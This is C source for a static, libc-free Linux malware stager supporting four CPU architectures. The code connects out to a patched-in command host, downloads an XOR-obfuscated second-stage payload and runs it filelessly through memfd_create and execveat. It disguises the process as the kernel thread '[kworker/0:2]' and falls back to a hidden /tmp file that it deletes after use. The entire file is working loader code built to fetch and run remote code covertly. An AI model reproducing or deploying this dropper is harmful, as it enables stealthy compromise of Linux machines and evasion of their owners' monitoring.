/*
 * Linux Stage 小体积加载器（纯 syscall freestanding，-nostdlib -static）
 * 与原版对齐点：零 GLIBC 动态依赖（静态 ELF，无 INTERP），兼容所有老 Linux 发行版；
 * 支持 IPv4 直连与 UDP DNS A 解析；收流后 memfd_create + execveat(AT_EMPTY_PATH) 纯内存执行，
 * argv[0] 伪装为 [kworker/0:2]；memfd 不可用时回退 /tmp/.vs<pid>（execve 失败立即 unlink）。
 * 占位：host_ph 8 组（01,09,03,04,05,06,07,08 各 4B）+ port_ph(d9 03) 各恰好 1 次。
 */
#include <stdint.h>
#include <stddef.h>

#if defined(__x86_64__)
#define NR_read 0
#define NR_write 1
#define NR_close 3
#define NR_lseek 8
#define NR_getpid 39
#define NR_nanosleep 35
#define NR_socket 41
#define NR_connect 42
#define NR_setsockopt 54
#define NR_openat 257
#define NR_unlinkat 263
#define NR_fchmod 91
#define NR_execve 59
#define NR_memfd_create 319
#define NR_execveat 322
#elif defined(__i386__)
#define NR_read 3
#define NR_write 4
#define NR_close 6
#define NR_lseek 19
#define NR_getpid 20
#define NR_nanosleep 162
#define NR_socketcall 102
#define NR_openat 295
#define NR_unlinkat 296
#define NR_fchmod 94
#define NR_execve 11
#define NR_memfd_create 356
#define NR_execveat 358
#elif defined(__arm__)
#define NR_read 3
#define NR_write 4
#define NR_close 6
#define NR_lseek 19
#define NR_getpid 20
#define NR_nanosleep 162
#define NR_socketcall 102
#define NR_openat 322
#define NR_unlinkat 328
#define NR_fchmod 94
#define NR_execve 11
#define NR_memfd_create 385
#define NR_execveat 387
#elif defined(__aarch64__)
#define NR_read 63
#define NR_write 64
#define NR_close 57
#define NR_lseek 62
#define NR_getpid 172
#define NR_nanosleep 101
#define NR_socket 198
#define NR_connect 203
#define NR_setsockopt 208
#define NR_openat 56
#define NR_unlinkat 35
#define NR_fchmod 52
#define NR_execve 221
#define NR_memfd_create 279
#define NR_execveat 281
#else
#error unsupported linux arch
#endif

#ifndef PLATFORM_TOKEN
#error PLATFORM_TOKEN required
#endif
#ifndef PLATFORM_CODE
#error PLATFORM_CODE required
#endif

__attribute__((used)) char *g_envp = 0;

void *memcpy(void *dst, const void *src, size_t n) {
	unsigned char *d = (unsigned char *)dst;
	const unsigned char *s = (const unsigned char *)src;
	while (n--) *d++ = *s++;
	return dst;
}
void *memmove(void *dst, const void *src, size_t n) {
	unsigned char *d = (unsigned char *)dst;
	const unsigned char *s = (const unsigned char *)src;
	if (d < s) { while (n--) *d++ = *s++; }
	else { d += n; s += n; while (n--) *--d = *--s; }
	return dst;
}
void *memset(void *dst, int c, size_t n) {
	unsigned char *d = (unsigned char *)dst;
	while (n--) *d++ = (unsigned char)c;
	return dst;
}
size_t strlen(const char *s) { size_t n = 0; while (s[n]) n++; return n; }

static long sc6(long n, long a1, long a2, long a3, long a4, long a5, long a6) {
#if defined(__x86_64__)
	register long r10 __asm__("r10") = a4;
	register long r8 __asm__("r8") = a5;
	register long r9 __asm__("r9") = a6;
	long ret;
	__asm__ volatile("syscall" : "=a"(ret)
		: "a"(n), "D"(a1), "S"(a2), "d"(a3), "r"(r10), "r"(r8), "r"(r9)
		: "rcx", "r11", "memory");
	return ret;
#elif defined(__i386__)
	long ret;
	(void)a6;
	__asm__ volatile("int $0x80" : "=a"(ret)
		: "a"(n), "b"(a1), "c"(a2), "d"(a3), "S"(a4), "D"(a5)
		: "memory");
	return ret;
#elif defined(__arm__)
	register long r7 __asm__("r7") = n;
	register long r0 __asm__("r0") = a1;
	register long r1 __asm__("r1") = a2;
	register long r2 __asm__("r2") = a3;
	register long r3 __asm__("r3") = a4;
	register long r4 __asm__("r4") = a5;
	register long r5 __asm__("r5") = a6;
	__asm__ volatile("svc #0" : "+r"(r0)
		: "r"(r7), "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5)
		: "memory", "cc");
	return r0;
#elif defined(__aarch64__)
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a1;
	register long x1 __asm__("x1") = a2;
	register long x2 __asm__("x2") = a3;
	register long x3 __asm__("x3") = a4;
	register long x4 __asm__("x4") = a5;
	register long x5 __asm__("x5") = a6;
	__asm__ volatile("svc #0" : "+r"(x0)
		: "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
		: "memory", "cc");
	return x0;
#endif
}
static long sc0(long n) { return sc6(n,0,0,0,0,0,0); }
static long sc1(long n, long a1) { return sc6(n,a1,0,0,0,0,0); }
static long sc2(long n, long a1, long a2) { return sc6(n,a1,a2,0,0,0,0); }
static long sc3(long n, long a1, long a2, long a3) { return sc6(n,a1,a2,a3,0,0,0); }
static long sc4(long n, long a1, long a2, long a3, long a4) { return sc6(n,a1,a2,a3,a4,0,0); }
static long sc5(long n, long a1, long a2, long a3, long a4, long a5) { return sc6(n,a1,a2,a3,a4,a5,0); }

static long sys_open_ro(const char *p) { return sc4(NR_openat, -100, (long)p, 0, 0); }
static long sys_open_wr(const char *p, unsigned mode) { return sc4(NR_openat, -100, (long)p, 1|64|512, mode); }
static long sys_read(long fd, void *b, size_t n) { return sc3(NR_read, fd, (long)b, n); }
static long sys_write(long fd, const void *b, size_t n) { return sc3(NR_write, fd, (long)b, n); }
static long sys_close(long fd) { return sc1(NR_close, fd); }

static long sock_create(long domain, long type, long proto) {
#if defined(NR_socketcall)
	unsigned long a[3] = {(unsigned long)domain, (unsigned long)type, (unsigned long)proto};
	return sc2(NR_socketcall, 1, (long)a);
#else
	return sc3(NR_socket, domain, type, proto);
#endif
}
static long sock_connect(long fd, const void *sa, long len) {
#if defined(NR_socketcall)
	unsigned long a[3] = {(unsigned long)fd, (unsigned long)sa, (unsigned long)len};
	return sc2(NR_socketcall, 3, (long)a);
#else
	return sc3(NR_connect, fd, (long)sa, len);
#endif
}
static void sock_timeout3s(long fd) {
	unsigned long tv[2] = {3, 0};
#if defined(NR_socketcall)
	unsigned long a[5] = {(unsigned long)fd, 1, 20, (unsigned long)tv, sizeof(tv)};
	sc2(NR_socketcall, 14, (long)a);
#else
	sc5(NR_setsockopt, fd, 1, 20, (long)tv, sizeof(tv));
#endif
}
static void sleep_1s(void) {
	unsigned long ts[2] = {1, 0};
	sc2(NR_nanosleep, (long)ts, 0);
}

static const unsigned char token[6] = PLATFORM_TOKEN;
static const char platform_code[] = PLATFORM_CODE;
__attribute__((used)) static unsigned char host_ph[32] = {
	1, 1, 1, 1, 9, 9, 9, 9, 3, 3, 3, 3, 4, 4, 4, 4,
	5, 5, 5, 5, 6, 6, 6, 6, 7, 7, 7, 7, 8, 8, 8, 8,
};
__attribute__((used)) static unsigned char port_ph[2] = {0xd9, 0x03};

static void put_u_dec(char *dst, size_t cap, size_t *pos, unsigned long v) {
	static const unsigned long divs[10] = {1000000000UL,100000000UL,10000000UL,1000000UL,100000UL,10000UL,1000UL,100UL,10UL,1UL};
	int started = 0;
	for (int i = 0; i < 10; i++) {
		unsigned long d = divs[i];
		unsigned dig = 0;
		while (v >= d) { v -= d; dig++; }
		if (dig || d == 1 || started) {
			started = 1;
			if (*pos + 1 < cap) dst[*pos] = (char)('0' + dig);
			(*pos)++;
		}
	}
}
static void put_str(char *dst, size_t cap, size_t *pos, const char *s) {
	while (*s) { if (*pos + 1 < cap) dst[*pos] = *s; (*pos)++; s++; }
}
static void finish_str(char *dst, size_t cap, size_t pos) {
	if (pos < cap) dst[pos] = 0; else if (cap > 0) dst[cap - 1] = 0;
}

static int parse_ipv4(const char *s, unsigned char out[4]) {
	for (int i = 0; i < 4; i++) {
		if (*s < '0' || *s > '9') return -1;
		int v = 0, cnt = 0;
		while (*s >= '0' && *s <= '9') {
			v = v * 10 + (*s - '0'); s++; cnt++;
			if (cnt > 3 || v > 255) return -1;
		}
		out[i] = (unsigned char)v;
		if (i < 3) { if (*s != '.') return -1; s++; }
	}
	return *s == 0 ? 0 : -1;
}

static int resolve_host(const char *host, unsigned char out_ip[4]) {
	if (parse_ipv4(host, out_ip) == 0) return 0;

	unsigned char dns_ip[4] = {223, 5, 5, 5};
	{
		long cfd = sys_open_ro("/etc/resolv.conf");
		if (cfd >= 0) {
			char conf[2048];
			long rn = sys_read(cfd, conf, sizeof(conf) - 1);
			sys_close(cfd);
			if (rn > 0) {
				conf[rn] = 0;
				for (long i = 0; i + 10 < rn; i++) {
					if ((i == 0 || conf[i-1] == '\n') && conf[i] == 'n' && conf[i+1] == 'a' &&
					    conf[i+2] == 'm' && conf[i+3] == 'e' && conf[i+4] == 's' &&
					    conf[i+5] == 'e' && conf[i+6] == 'r' && conf[i+7] == 'v' &&
					    conf[i+8] == 'e' && conf[i+9] == 'r') {
						long j = i + 10;
						while (j < rn && (conf[j] == ' ' || conf[j] == '\t')) j++;
						char ipbuf[32]; int k = 0;
						while (j < rn && k < 31 && conf[j] != '\n' && conf[j] != '\r' && conf[j] != ' ' && conf[j] != '\t') {
							ipbuf[k++] = conf[j]; j++;
						}
						ipbuf[k] = 0;
						unsigned char cand[4];
						if (parse_ipv4(ipbuf, cand) == 0) {
							memcpy(dns_ip, cand, 4);
							break;
						}
					}
				}
			}
		}
	}

	unsigned char q[300];
	size_t qn = 0;
	unsigned short qid = (unsigned short)((sc0(NR_getpid) & 0x7fff) | 1);
	q[qn++] = (unsigned char)(qid >> 8); q[qn++] = (unsigned char)(qid & 0xff);
	q[qn++] = 0x01; q[qn++] = 0x00;
	q[qn++] = 0; q[qn++] = 1;
	q[qn++] = 0; q[qn++] = 0; q[qn++] = 0; q[qn++] = 0; q[qn++] = 0; q[qn++] = 0;

	const char *p = host;
	while (*p && qn < 260) {
		const char *dot = p; size_t llen = 0;
		while (dot[llen] && dot[llen] != '.') llen++;
		if (llen == 0 || llen > 63) return -1;
		q[qn++] = (unsigned char)llen;
		memcpy(q + qn, p, llen); qn += llen;
		p += llen;
		if (*p == '.') p++;
	}
	q[qn++] = 0;
	q[qn++] = 0; q[qn++] = 1; q[qn++] = 0; q[qn++] = 1;

	unsigned char sa[16];
	memset(sa, 0, sizeof(sa));
	sa[0] = 2; sa[1] = 0; sa[2] = 0; sa[3] = 53;
	memcpy(sa + 4, dns_ip, 4);

	for (int attempt = 0; attempt < 2; attempt++) {
		long ufd = sock_create(2, 2, 0);
		if (ufd < 0) return -1;
		sock_timeout3s(ufd);
		if (sock_connect(ufd, sa, 16) != 0) { sys_close(ufd); return -1; }
		if (sys_write(ufd, q, qn) <= 0) { sys_close(ufd); continue; }
		unsigned char rbuf[1500];
		long rn = sys_read(ufd, rbuf, sizeof(rbuf));
		sys_close(ufd);
		if (rn < 12) continue;
		unsigned ancount = ((unsigned)rbuf[6] << 8) | rbuf[7];
		size_t off = 12;
		while (off < (size_t)rn && rbuf[off] != 0) {
			if ((rbuf[off] & 0xc0) == 0xc0) { off += 2; goto q_done; }
			off += rbuf[off] + 1;
		}
		off += 1;
	q_done:
		off += 4;
		for (unsigned a = 0; a < ancount && off + 12 <= (size_t)rn; a++) {
			if ((rbuf[off] & 0xc0) == 0xc0) {
				off += 2;
			} else {
				while (off < (size_t)rn && rbuf[off] != 0) {
					if ((rbuf[off] & 0xc0) == 0xc0) { off += 2; goto name_jumped; }
					off += rbuf[off] + 1;
				}
				off += 1;
			}
		name_jumped:
			if (off + 10 > (size_t)rn) break;
			unsigned rtype = ((unsigned)rbuf[off] << 8) | rbuf[off+1];
			unsigned rclass = ((unsigned)rbuf[off+2] << 8) | rbuf[off+3];
			unsigned rdlen = ((unsigned)rbuf[off+8] << 8) | rbuf[off+9];
			off += 10;
			if (off + rdlen > (size_t)rn) break;
			if (rtype == 1 && rclass == 1 && rdlen == 4) {
				memcpy(out_ip, rbuf + off, 4);
				return 0;
			}
			off += rdlen;
		}
	}
	return -1;
}

static int sock_dial(const char *host, unsigned port) {
	unsigned char ip[4];
	if (resolve_host(host, ip) != 0) return -1;
	long fd = sock_create(2, 1, 0);
	if (fd < 0) return -1;
	unsigned char sa[16];
	memset(sa, 0, sizeof(sa));
	sa[0] = 2; sa[1] = 0;
	sa[2] = (unsigned char)(port >> 8); sa[3] = (unsigned char)(port & 0xff);
	memcpy(sa + 4, ip, 4);
	if (sock_connect(fd, sa, 16) != 0) { sys_close(fd); return -1; }
	return fd;
}

static long write_all_fd(long fd, const unsigned char *p, size_t n) {
	size_t off = 0;
	while (off < n) {
		long w = sys_write(fd, p + off, n - off);
		if (w <= 0) return -1;
		off += (size_t)w;
	}
	return 0;
}

#define MAX_STAGE_BYTES (64u * 1024u * 1024u)
static unsigned char g_stage[MAX_STAGE_BYTES];

static int recv_stage(long fd) {
	size_t len = 0;
	for (;;) {
		if (len >= sizeof(g_stage)) return -1;
		size_t want = 65536;
		if (sizeof(g_stage) - len < want) want = sizeof(g_stage) - len;
		long n = sys_read(fd, g_stage + len, want);
		if (n > 0) { len += (size_t)n; continue; }
		if (n == 0) break;
		if (n == -4) continue;
		return len > 0 ? 0 : -1;
	}
	return len > 0 ? (int)len : -1;
}

static int find_http_sep(const unsigned char *p, size_t n) {
	for (size_t i = 0; i + 4 <= n; i++) {
		if (p[i] == '\r' && p[i+1] == '\n' && p[i+2] == '\r' && p[i+3] == '\n') return (int)(i + 4);
	}
	return -1;
}

static void run_linux_payload(const unsigned char *data, size_t len) {
	char arg0[] = "[kworker/0:2]";
	char *av[2]; av[0] = arg0; av[1] = 0;
	char **envp = (char **)g_envp;
	long mfd = sc3(NR_memfd_create, (long)"m", 0, 0);
	if (mfd >= 0) {
		if (write_all_fd(mfd, data, len) == 0) {
			sc3(NR_lseek, mfd, 0, 0);
			sc5(NR_execveat, mfd, (long)"", (long)av, (long)envp, 0x1000);
			char p[48]; size_t pos = 0;
			put_str(p, sizeof(p), &pos, "/proc/self/fd/");
			put_u_dec(p, sizeof(p), &pos, (unsigned long)mfd);
			finish_str(p, sizeof(p), pos);
			sc3(NR_execve, (long)p, (long)av, (long)envp);
		}
		sys_close(mfd);
	}
	char path[48]; size_t pos = 0;
	put_str(path, sizeof(path), &pos, "/tmp/.vs");
	put_u_dec(path, sizeof(path), &pos, (unsigned long)sc0(NR_getpid));
	finish_str(path, sizeof(path), pos);
	long tfd = sys_open_wr(path, 0700);
	if (tfd >= 0) {
		if (write_all_fd(tfd, data, len) == 0) {
			sc2(NR_fchmod, tfd, 0700);
			sys_close(tfd);
			sc3(NR_execve, (long)path, (long)av, (long)envp);
			sc3(NR_unlinkat, -100, (long)path, 0);
		} else {
			sys_close(tfd);
			sc3(NR_unlinkat, -100, (long)path, 0);
		}
	}
}

__attribute__((used)) int linux_stage_main(void) {
	char host[33];
	memcpy(host, host_ph, 32);
	host[32] = 0;
	unsigned port = ((unsigned)port_ph[0] << 8) | (unsigned)port_ph[1];
	if (host[0] == 0 || port == 0) return 1;

	long fd = -1;
	for (int i = 0; i < 15; i++) {
		fd = sock_dial(host, port);
		if (fd >= 0) break;
		sleep_1s();
	}
	if (fd < 0) return 2;

#ifdef USE_HTTP
	char req[512]; size_t rp = 0;
	put_str(req, sizeof(req), &rp, "GET /?a=");
	put_str(req, sizeof(req), &rp, platform_code);
	put_str(req, sizeof(req), &rp, "&h=");
	put_str(req, sizeof(req), &rp, host);
	put_str(req, sizeof(req), &rp, "&t=ws_&p=");
	put_u_dec(req, sizeof(req), &rp, port);
	put_str(req, sizeof(req), &rp, " HTTP/1.1\r\nHost: ");
	put_str(req, sizeof(req), &rp, host);
	if (rp + 1 < sizeof(req)) req[rp++] = ':';
	put_u_dec(req, sizeof(req), &rp, port);
	put_str(req, sizeof(req), &rp, "\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n");
	finish_str(req, sizeof(req), rp);
	if (rp >= sizeof(req) || write_all_fd(fd, (const unsigned char *)req, rp) != 0) { sys_close(fd); return 3; }
#else
	unsigned char req[40];
	memcpy(req, token, 6);
	req[6] = (unsigned char)(port >> 8);
	req[7] = (unsigned char)(port & 0xff);
	memcpy(req + 8, host_ph, 32);
	if (write_all_fd(fd, req, sizeof(req)) != 0) { sys_close(fd); return 3; }
#endif

	int got = recv_stage(fd);
	sys_close(fd);
	if (got < 0) return 3;
	size_t len = (size_t)got;
	unsigned char *body = g_stage;
#ifdef USE_HTTP
	int sep = find_http_sep(g_stage, len);
	if (sep < 0) return 4;
	size_t blen = len - (size_t)sep;
	body = g_stage + sep;
	for (size_t i = 0; i + 16 < (size_t)sep; i++) {
		if ((g_stage[i] == 'C' || g_stage[i] == 'c') &&
		    (g_stage[i+1] == 'L' || g_stage[i+1] == 'l')) {
			size_t k = i + 14;
			while (k < (size_t)sep && (g_stage[k] == ' ' || g_stage[k] == '\t')) k++;
			if (k < (size_t)sep && g_stage[k] >= '0' && g_stage[k] <= '9') {
				size_t v = 0;
				while (k < (size_t)sep && g_stage[k] >= '0' && g_stage[k] <= '9') {
					v = v * 10 + (size_t)(g_stage[k] - '0'); k++;
				}
				if (v <= blen) blen = v;
			}
			break;
		}
	}
	len = blen;
#endif
	if (len < 64) return 4;
	for (size_t i = 0; i < len; i++) body[i] ^= 0x99;
	run_linux_payload(body, len);
	return 5;
}

#if defined(__x86_64__)
__asm__(
".globl _start\n"
"_start:\n"
"mov (%rsp), %rax\n"
"lea 16(%rsp,%rax,8), %rdx\n"
"mov %rdx, g_envp(%rip)\n"
"and $-16, %rsp\n"
"call linux_stage_main\n"
"mov %eax, %edi\n"
"mov $231, %eax\n"
"syscall\n"
);
#elif defined(__i386__)
__asm__(
".globl _start\n"
"_start:\n"
"mov (%esp), %eax\n"
"lea 8(%esp,%eax,4), %edx\n"
"mov %edx, g_envp\n"
"and $-16, %esp\n"
"call linux_stage_main\n"
"mov %eax, %ebx\n"
"mov $252, %eax\n"
"int $0x80\n"
);
#elif defined(__arm__)
__asm__(
".syntax unified\n"
".arm\n"
".globl _start\n"
"_start:\n"
"ldr r0, [sp]\n"
"add r1, sp, #8\n"
"add r1, r1, r0, lsl #2\n"
"ldr r2, =g_envp\n"
"str r1, [r2]\n"
"bl linux_stage_main\n"
"mov r7, #248\n"
"svc #0\n"
);
#elif defined(__aarch64__)
__asm__(
".globl _start\n"
"_start:\n"
"ldr x0, [sp]\n"
"add x1, sp, #16\n"
"add x1, x1, x0, lsl #3\n"
"adrp x2, g_envp\n"
"add x2, x2, :lo12:g_envp\n"
"str x1, [x2]\n"
"bl linux_stage_main\n"
"mov x8, #94\n"
"svc #0\n"
);
#endif
